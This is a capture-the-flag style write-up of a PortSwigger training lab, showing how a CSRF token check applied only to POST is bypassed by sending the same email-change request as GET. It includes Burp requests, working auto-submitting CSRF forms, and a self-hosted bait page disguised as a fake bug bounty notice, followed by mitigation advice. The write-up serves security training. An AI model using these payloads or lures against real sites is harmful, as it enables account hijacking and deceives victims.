# 02 Lab: CSRF Where Token Validation Depends on Request Method

> **Lab URL:** [PortSwigger Web Security Academy](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method)
> **Category:** Cross-site request forgery (CSRF)
> **Difficulty:** 🟡 Practitioner
> **Status:** ✅ Solved

---

## 📋 Lab Description

This lab's email change function appears to be protected by a CSRF token on first glance: a `POST /my-account/change-email` request with a missing or incorrect `csrf` parameter is rejected with `400 Bad Request` / `"Invalid CSRF token"`.

The flaw is that this validation is only enforced for the `POST` **method**. The same endpoint also accepts a `GET` request with the parameters in the query string — and when the request method is `GET`, the server performs **no CSRF check at all**, not even requiring the `csrf` parameter to be present. This lets an attacker drop the token entirely and still perform the action.

To solve the lab, change the viewer's email address using a CSRF attack that uses a `GET` request, without needing a valid token.

> **Scope:** This walkthrough is for the intentionally vulnerable PortSwigger training lab only. Do not test these techniques against systems you do not own or have explicit authorization to test.

---

## 🔍 Reconnaissance

### Step 1: Confirm the POST endpoint validates the CSRF token

With Burp Suite running, intercept a normal **Update email** submission and tamper with the `csrf` parameter:

```
POST /my-account/change-email HTTP/2
Cookie: session=...
Content-Type: application/x-www-form-urlencoded

email=normal1%40example.com&csrf=1cTyvVSS9XhxvomJRSn7eZn7zYvYWCcA
```

The server rejects it:

```
HTTP/2 400 Bad Request
"Invalid CSRF token"
```

<img width="2559" height="1251" alt="Screenshot_2026-12-06_16_02_35" src="https://github.com/user-attachments/assets/106adc56-52b7-4c73-b1eb-225e57eb15c5" />


### Step 2: Try the same action as a GET request, with no token at all

Send the same action as a `GET` request, in Burp, with the `csrf` parameter removed entirely:

```
GET /my-account/change-email?email=seclist%40example.com HTTP/2
Cookie: session=...
```

The server accepts it and performs the change:

```
HTTP/2 302 Found
Location: /my-account?id=wiener
```

This confirms the vulnerability: CSRF token validation is applied only when the request method is `POST`, and is skipped entirely for `GET`.

<img width="2559" height="1251" alt="Screenshot_2026-12-06_16_05_37" src="https://github.com/user-attachments/assets/80562252-a042-444e-922d-458452d78fef" />


### Step 3: Confirm the change took effect

Load **My Account** in the browser. The email has indeed changed to the value from the GET request, confirming the bypass works outside of Burp too (the lab is still "Not solved" at this point, since no victim has been attacked yet).

<img width="2559" height="1251" alt="Screenshot_2026-12-06_16_07_28" src="https://github.com/user-attachments/assets/a588b0f8-94ce-4215-8859-793ea2ace7c0" />


---

## 🚀 Exploitation

### Step 4: Build and deliver the exploit via the PortSwigger exploit server

Since the vulnerable action now only needs a `GET` request, a CSRF PoC doesn't even need a form submission — but using a hidden auto-submitting form keeps it reliable across browsers:

```html
<form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="GET">
    <input type="hidden" name="email" value="seclist3@example.com" />
</form>
<script>
    document.forms[0].submit();
</script>
```

Hosting this on the exploit server and delivering it to the victim triggers the email change without any token, and the lab banner flips to **Solved**.

<img width="2559" height="1251" alt="Screenshot_2026-12-06_16_23_20" src="https://github.com/user-attachments/assets/ceecf21b-332c-440e-849c-d94075a4e7d4" />



### Step 5: Reproduce the attack with a self-hosted exploit page

To confirm the exploit works outside of PortSwigger's own exploit server too, the same technique was hosted locally with a simple Python web server, with the malicious form disguised behind a social-engineering pretext (a fake "bug bounty" notification):

```bash
python3 -m http.server 80
```

The server log confirms the page was requested and served to the browser visiting it:

```
127.0.0.1 - - [06/Dec/2026 16:27:09] "GET /csrf2.html HTTP/1.1" 200 -
127.0.0.1 - - [06/Dec/2026 16:28:51] "GET /csrf2.html HTTP/1.1" 200 -
```

<img width="2317" height="654" alt="Screenshot_2026-12-06_16_29_11(1)" src="https://github.com/user-attachments/assets/e1bf774b-2bfa-4b55-91ad-9dede835f42f" />


### Step 6: Confirm the self-hosted exploit also changes the victim's email

After visiting the locally-hosted page, **My Account** shows the email has changed to the value from the hidden form, confirming the exact same GET-based CSRF bypass works from any attacker-controlled page, not just the official exploit server.


### Step 7: Full source of the self-hosted exploit

```html
<html>
  <body>
    <h>Welcome to international bug bounty program.</h>
    <p>From your past exprience you recived 1000$ bounty.</p>

    <form action="https://<lab-id>.web-security-academy.net/my-account/change-email" method="GET">
      <input type="hidden" name="email" value="test2@gmail.com" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```
<img width="2559" height="1251" alt="Screenshot_2026-12-06_17_17_19" src="https://github.com/user-attachments/assets/a4fd2f66-813d-4339-90b2-34578e6d54a3" />

<img width="1658" height="377" alt="Screenshot_2026-12-06_16_28_53(1)" src="https://github.com/user-attachments/assets/880c7755-982c-4968-bcc7-8e15f3f51f7c" />

<img width="2559" height="1251" alt="Screenshot_2026-12-06_16_29_04" src="https://github.com/user-attachments/assets/b78a9f42-4853-45e1-890e-4630e65cea39" />


---

## 🔄 Attack Flow Summary

| Step | Action | Expected result |
|---|---|---|
| 1 | Tamper with the `csrf` parameter in a POST request | Rejected: `400 Bad Request`, "Invalid CSRF token" |
| 2 | Send the same action as a GET request with no `csrf` parameter | Accepted: `302 Found`, email changed |
| 3 | Reload My Account | Email change confirmed manually |
| 4 | Host a GET-based auto-submitting form on the exploit server and deliver it | Victim's email changes; lab marked as solved |
| 5–7 | Reproduce the same exploit via a self-hosted page (`python3 -m http.server`) | Confirms the bypass works from any attacker-controlled site, not just the official exploit server |

---

## 🧠 Key Takeaways

### 1. Root cause

The server validates the CSRF token only for one HTTP method (`POST`) while leaving an equivalent, state-changing code path (`GET` to the same endpoint) completely unprotected. An inconsistency in how a defense is applied across methods/routes is just as exploitable as having no defense at all.

### 2. Impact

An attacker can perform the protected action (changing the account's email address) on behalf of any logged-in victim, with nothing more than getting them to load a page or even just an `<img>`-style GET request — a GET-based CSRF is often easier to deliver than a POST-based one, since it doesn't require an auto-submitting form at all in many cases.

### 3. Mitigation strategies

| Defense | Recommendation |
|---|---|
| **Apply CSRF protection uniformly across all methods** | Validate the CSRF token for every method capable of performing the action (GET, POST, PUT, DELETE), not just one. |
| **Never allow state-changing actions via GET** | GET requests should be idempotent and side-effect-free; state changes belong on POST/PUT/DELETE, which are harder to trigger via a plain link or image tag. |
| **Use `SameSite` cookies** | `SameSite=Lax` or `Strict` on the session cookie prevents it from being sent on most cross-site requests, including GET navigations from a third-party page in many cases. |
| **Centralize CSRF enforcement** | Enforce token validation in one consistent place (e.g. framework-level middleware) applied to all mutating routes, rather than per-handler logic that can diverge between methods. |
| **Test every method a route accepts** | Security testing should check each HTTP method a sensitive endpoint responds to, not just the one the UI normally uses. |

---

## 📚 References

- [PortSwigger — Cross-site request forgery (CSRF)](https://portswigger.net/web-security/csrf)
- [PortSwigger — CSRF where token validation depends on request method (lab)](https://portswigger.net/web-security/csrf/bypassing-token-validation/lab-token-validation-depends-on-request-method)
- [OWASP — Cross-Site Request Forgery Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html)

---

## 📸 Screenshots

All screenshots above:

1. `01-burp-post-invalid-csrf-token.png` — tampered CSRF token in a POST request rejected with 400
2. `02-burp-get-no-csrf-token-success.png` — a GET request with no `csrf` parameter at all succeeding with 302
3. `03-my-account-email-changed-manually.png` — My Account confirming the manual GET bypass, lab still Not solved
4. `04-exploit-server-solved.png` — the exploit server's GET-based form, with the lab marked as solved
5. `05-local-server-bait-page.png` — the self-hosted bait page served via `python3 -m http.server`
6. `06-local-server-log.png` — the local server's log showing the page being served
7. `07-my-account-email-changed-local-exploit.png` — My Account after visiting the self-hosted exploit, email changed
8. `08-csrf2-html-source.png` — full source of the self-hosted exploit page

> 📝 **Author:** Saber Hasan Swoyon
> 📅 **Date solved:** 2026-12-06
